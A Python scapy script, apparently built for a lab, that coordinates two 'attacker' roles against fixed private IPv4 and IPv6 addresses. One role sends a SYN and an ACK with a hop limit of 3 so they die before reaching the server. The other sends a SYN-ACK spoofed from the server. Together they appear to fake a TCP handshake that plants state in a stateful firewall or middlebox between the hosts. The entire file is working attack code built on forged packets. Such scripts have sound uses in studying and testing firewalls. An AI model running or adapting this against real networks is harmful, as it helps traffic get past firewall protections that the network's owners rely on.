#!/usr/bin/env python3
import argparse
import time
from scapy.all import IP, IPv6, TCP, send, conf

conf.verb = 0

V4 = {"ac": "10.0.5.1", "server": "10.0.4.2"}
V6 = {"ac": "fd00:5::1", "server": "fd00:4::2"}
SPORT, DPORT = 40000, 80
CLIENT_ISN, SERVER_ISN = 1000, 2000
DEAD = 3


def l3(fam, src, dst, hops):
    if fam == 6:
        return IPv6(src=src, dst=dst, hlim=hops)
    return IP(src=src, dst=dst, ttl=hops)


def run_attackerc(fam, ack_delay):
    a = V6 if fam == 6 else V4
    send(l3(fam, a["ac"], a["server"], DEAD) /
         TCP(sport=SPORT, dport=DPORT, flags="S", seq=CLIENT_ISN))
    print(f"{time.strftime('%H:%M:%S')} v{fam} SYN  hops={DEAD} "
          f"{a['ac']}:{SPORT} -> {a['server']}:{DPORT} seq={CLIENT_ISN}")
    time.sleep(ack_delay)
    send(l3(fam, a["ac"], a["server"], DEAD) /
         TCP(sport=SPORT, dport=DPORT, flags="A",
             seq=CLIENT_ISN + 1, ack=SERVER_ISN + 1))
    print(f"{time.strftime('%H:%M:%S')} v{fam} ACK  hops={DEAD} "
          f"seq={CLIENT_ISN + 1} ack={SERVER_ISN + 1}")


def run_attackers(fam, synack_delay):
    a = V6 if fam == 6 else V4
    time.sleep(synack_delay)
    send(l3(fam, a["server"], a["ac"], 64) /
         TCP(sport=DPORT, dport=SPORT, flags="SA",
             seq=SERVER_ISN, ack=CLIENT_ISN + 1))
    print(f"{time.strftime('%H:%M:%S')} v{fam} forged SYN-ACK "
          f"{a['server']}:{DPORT} -> {a['ac']}:{SPORT} "
          f"seq={SERVER_ISN} ack={CLIENT_ISN + 1}")


def main():
    p = argparse.ArgumentParser()
    p.add_argument("role", choices=["attackerc", "attackers"])
    p.add_argument("--family", type=int, choices=[4, 6], default=4)
    p.add_argument("--synack-delay", type=float, default=2.0)
    p.add_argument("--ack-delay", type=float, default=4.0)
    a = p.parse_args()
    run_attackerc(a.family, a.ack_delay) if a.role == "attackerc" else run_attackers(a.family, a.synack_delay)


if __name__ == "__main__":
    main()
